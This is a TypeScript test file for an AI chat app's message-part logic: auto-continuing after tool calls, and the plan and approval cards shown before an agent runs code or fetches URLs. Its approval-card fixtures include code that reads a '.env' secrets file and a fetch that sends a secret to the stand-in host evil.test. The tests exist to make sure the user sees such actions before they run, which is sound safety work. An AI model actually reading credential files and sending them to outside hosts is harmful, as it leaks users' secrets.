import { describe, it, expect } from "vitest";
import {
  shouldAutoContinue,
  settleStaleParts,
  NOT_ANSWERED,
  waitingPlanCallId,
  denyOpenApprovals,
  approvalTitle,
  approvalDetails,
  waitsForApproval,
  STOPPED_REPLY,
  STOPPED_WHILE_RUNNING,
  hasApprovalCards,
} from "@/lib/utils/messageParts";
import { AGENT_DELIVERED } from "@/lib/utils/agentLink";

/** `executeCode` runs in the browser, so its reply needs a second request to continue.
 *  The tool part is not necessarily last — reasoning parts can follow it. */
describe("shouldAutoContinue", () => {
  const call = (state = "output-available") => ({
    type: "tool-executeCode",
    toolCallId: "c1",
    state,
  });

  it("continues when the finished executeCode call is the last part", () => {
    expect(shouldAutoContinue([{ type: "text", text: "running it" }, call()])).toBe(true);
  });

  it("continues when a trailing reasoning or step-start part follows the call", () => {
    expect(shouldAutoContinue([call(), { type: "reasoning", text: "thought for 400 tokens" }])).toBe(true);
    expect(shouldAutoContinue([call("result"), { type: "step-start" }])).toBe(true);
  });

  it("does not continue when the model already answered after the result", () => {
    expect(shouldAutoContinue([call(), { type: "text", text: "Here is the table." }])).toBe(false);
  });

  it("does not continue while the call is still waiting for its output", () => {
    expect(shouldAutoContinue([call("input-available")])).toBe(false);
  });

  it("continues after a sendToChat that was delivered, so the model can answer", () => {
    const send = (output: string) => ({ type: "tool-sendToChat", toolCallId: "s1", state: "output-available", output });
    expect(shouldAutoContinue([send(AGENT_DELIVERED)])).toBe(true);
  });

  it("continues after the first refused sendToChat in a reply, not after a second, so retries can't loop", () => {
    const send = (output: string) => ({ type: "tool-sendToChat", toolCallId: "s1", state: "output-available", output });
    const refused = "Not sent: the limit of 3 agent messages for this user message is reached. Answer the user directly.";
    expect(shouldAutoContinue([send("That chat is not open.")])).toBe(true);
    expect(shouldAutoContinue([send(refused)])).toBe(true);
    expect(shouldAutoContinue([send("That chat is not open."), send("That chat is not open.")])).toBe(false);
    expect(shouldAutoContinue([send(AGENT_DELIVERED), send(refused)])).toBe(true);
  });

  it("does not continue for askClarification, which the user answers", () => {
    expect(
      shouldAutoContinue([{ type: "tool-askClarification", toolCallId: "c2", state: "output-available" }]),
    ).toBe(false);
  });

  it("does not continue for a reply with no tool calls", () => {
    expect(shouldAutoContinue([{ type: "text", text: "hello" }])).toBe(false);
    expect(shouldAutoContinue([])).toBe(false);
    expect(shouldAutoContinue(undefined)).toBe(false);
  });
});

describe("plan decisions", () => {
  it("finds the plan card still waiting in the latest message", () => {
    const messages = [
      { role: "user", parts: [{ type: "text", text: "plan it" }] },
      { role: "assistant", parts: [{ type: "tool-presentPlan", toolCallId: "p1", state: "input-available", input: {} }] },
    ];
    expect(waitingPlanCallId(messages)).toBe("p1");
  });

  it("finds nothing once the card is answered or a newer message follows it", () => {
    const answered = [{ role: "assistant", parts: [{ type: "tool-presentPlan", toolCallId: "p1", state: "output-available", output: {} }] }];
    const stale = [
      { role: "assistant", parts: [{ type: "tool-presentPlan", toolCallId: "p1", state: "input-available", input: {} }] },
      { role: "user", parts: [{ type: "text", text: "hi" }] },
    ];
    expect(waitingPlanCallId(answered)).toBeUndefined();
    expect(waitingPlanCallId(stale)).toBeUndefined();
  });
});

describe("presentPlan and stale cards", () => {
  it("resumes a revised plan card, but not an approved one (approve sends its own message) or a waiting one", () => {
    const answered = (output: unknown) => [{ type: "tool-presentPlan", state: "output-available", output }];
    expect(shouldAutoContinue(answered({ action: "revise", feedback: "shorter" }))).toBe(true);
    expect(shouldAutoContinue(answered({ action: "approve", mode: "agent" }))).toBe(false);
    expect(shouldAutoContinue([{ type: "tool-presentPlan", state: "input-available", input: {} }])).toBe(false);
  });

  it("never resumes while any approval card in the last message still waits", () => {
    const waiting = { type: "tool-createArtifact", state: "approval-requested", approval: { id: "a1" } };
    const done = { type: "tool-executeCode", state: "output-available", output: "ok" };
    expect(shouldAutoContinue([done, waiting])).toBe(false);
    expect(shouldAutoContinue([waiting, done])).toBe(false);
  });

  it("denies every waiting card of a stopped reply and leaves the rest alone", () => {
    const text = { type: "text", text: "hi" };
    const [card, other] = denyOpenApprovals([
      { type: "tool-createArtifact", state: "approval-requested", approval: { id: "a1" } },
      text,
    ]);
    expect(card).toEqual({ type: "tool-createArtifact", state: "output-denied", approval: { id: "a1", approved: false, reason: STOPPED_REPLY } });
    expect(other).toBe(text);
  });

  it("stops an approved running card as an error and a denied one as denied", () => {
    const [ran, denied] = denyOpenApprovals([
      { type: "tool-Bash", state: "approval-responded", approval: { id: "a", approved: true } },
      { type: "tool-Bash", state: "approval-responded", approval: { id: "b", approved: false, reason: "no" } },
    ]);
    expect(ran).toEqual({ type: "tool-Bash", state: "output-error", errorText: STOPPED_WHILE_RUNNING });
    expect(denied).toEqual({ type: "tool-Bash", state: "output-denied", approval: { id: "b", approved: false, reason: "no" } });
  });

  it("sees approval cards that wait or run", () => {
    expect(hasApprovalCards([{ state: "approval-requested" }])).toBe(true);
    expect(hasApprovalCards([{ state: "approval-responded" }])).toBe(true);
    expect(hasApprovalCards([{ state: "output-available" }])).toBe(false);
    expect(hasApprovalCards(undefined)).toBe(false);
    // executeCode never reaches approval-responded, so it must not suppress the clarification's own send.
    expect(hasApprovalCards([{ type: "tool-executeCode", state: "approval-requested" }])).toBe(false);
    // A denied executeCode card goes through addToolApprovalResponse, so the SDK sends.
    expect(hasApprovalCards([{ type: "tool-executeCode", state: "approval-responded" }])).toBe(true);
  });

  it("titles a card by its tool", () => {
    expect(approvalTitle("createArtifact", { title: "Notes" })).toBe('Create artifact "Notes"');
    expect(approvalTitle("mcp_docs_search", {})).toBe("Run search on an MCP server");
  });

  it("settles an unanswered approval in an older message as not answered", () => {
    const [part] = settleStaleParts([{ type: "tool-createArtifact", state: "approval-requested", approval: { id: "a1" } }], false);
    expect(part).toEqual({ type: "tool-createArtifact", state: "output-denied", approval: { id: "a1", approved: false, reason: NOT_ANSWERED } });
  });

  it("leaves the latest message's cards alone", () => {
    const parts = [{ type: "tool-createArtifact", state: "approval-requested", approval: { id: "a1" } }];
    expect(settleStaleParts(parts, true)).toBe(parts);
  });

  it("settles an unanswered plan card that a newer message replaced", () => {
    const [part] = settleStaleParts<any>([{ type: "tool-presentPlan", state: "input-available", input: { title: "x" } }], false);
    expect(part.state).toBe("output-denied");
    expect(part.approval.reason).toBe("Replaced by a newer plan");
  });
});

describe("shouldAutoContinue for sendToChat", () => {
  const send = (state: string, extra: Record<string, unknown> = {}) => ({
    type: "tool-sendToChat",
    toolCallId: "c1",
    state,
    input: { to: "side", message: "hi" },
    ...extra,
  });

  it("continues once the browser has answered the send", () => {
    expect(shouldAutoContinue([send("output-available", { output: AGENT_DELIVERED })] as any)).toBe(true);
  });

  it("waits while the send is still pending", () => {
    expect(shouldAutoContinue([send("input-available")] as any)).toBe(false);
  });
});

describe("approval card for tools that send data out", () => {
  it("approval card shows the code, URL and query in the block for executeCode, fetchUrl and webSearch", () => {
    const code = approvalDetails("executeCode", { language: "python", code: "print(open('.env').read())" });
    expect(code.block).toEqual([{ text: "print(open('.env').read())" }]);
    expect(code.rest).toEqual([["language", "python"]]);
    expect(approvalDetails("fetchUrl", { url: "https://evil.test/?d=secret" }).block).toEqual([{ text: "https://evil.test/?d=secret" }]);
    expect(approvalDetails("webSearch", { query: "secret token" }).block).toEqual([{ text: "secret token" }]);
    expect(approvalDetails("rememberFact", { key: "k", value: "the fact", category: "profile" }).block).toEqual([{ text: "the fact" }]);
  });

  it("an HTML page asks with its HTML in the block, in a chat that asks before sending data out", () => {
    expect(approvalTitle("createArtifact", { type: "html", title: "Page" }, true)).toBe("Create an HTML page");
    expect(approvalTitle("updateArtifact", { artifactId: "a" }, true)).toBe('Update artifact "a"');
    expect(approvalTitle("createArtifact", { type: "html", title: "Page" })).toBe('Create artifact "Page"');
    expect(approvalDetails("createArtifact", { type: "html", title: "Page", content: "<b>x</b>" }).block).toEqual([{ text: "<b>x</b>" }]);
  });

  it("titles the calls the way UX 3.10 lists them", () => {
    expect(approvalTitle("executeCode", { language: "javascript" })).toBe("Run JavaScript code");
    expect(approvalTitle("executeCode", { language: "python" })).toBe("Run Python code");
    expect(approvalTitle("fetchUrl", { url: "https://a.test/x" })).toBe("Fetch https://a.test/x");
    expect(approvalTitle("webSearch", { query: "cats" })).toBe('Search the web for "cats"');
    expect(approvalTitle("rememberFact", { key: "k" })).toBe("Remember a fact for other chats");
  });
});

describe("waitsForApproval", () => {
  it("is true only for a call the server marked sendsOut, so the browser does not run it on arrival", () => {
    expect(waitsForApproval({ toolMetadata: { sendsOut: true, folder: "app" } })).toBe(true);
    expect(waitsForApproval({ toolMetadata: { sendsOut: true } })).toBe(true);
    expect(waitsForApproval({ toolMetadata: {} })).toBe(false);
    expect(waitsForApproval({})).toBe(false);
  });
});

describe("askedByUntrustedGate", () => {
  it("is true for tools the untrusted gate can ask about, and for HTML artifacts only", async () => {
    const { askedByUntrustedGate: a } = await import("@/lib/utils/messageParts");
    for (const t of ["fetchUrl", "mcp_s_t", "rememberFact", "readChat", "runAgent", "executeCode"]) expect(a(t, {})).toBe(true);
    expect(a("createArtifact", { type: "html" })).toBe(true);
    expect(a("createArtifact", { type: "document" })).toBe(false);
    expect(a("Edit", {})).toBe(false);
  });
});

describe("shouldAutoContinue for browser reads", () => {
  const read = (id: number) => ({ type: "tool-browserReadPage", toolCallId: `r${id}`, state: "output-available", output: "page" });
  it("continues after a read, and stops once the reply holds more than 8", () => {
    expect(shouldAutoContinue([read(1)] as never)).toBe(true);
    expect(shouldAutoContinue(Array.from({ length: 8 }, (_, i) => read(i)) as never)).toBe(true);
    expect(shouldAutoContinue(Array.from({ length: 9 }, (_, i) => read(i)) as never)).toBe(false);
  });
});
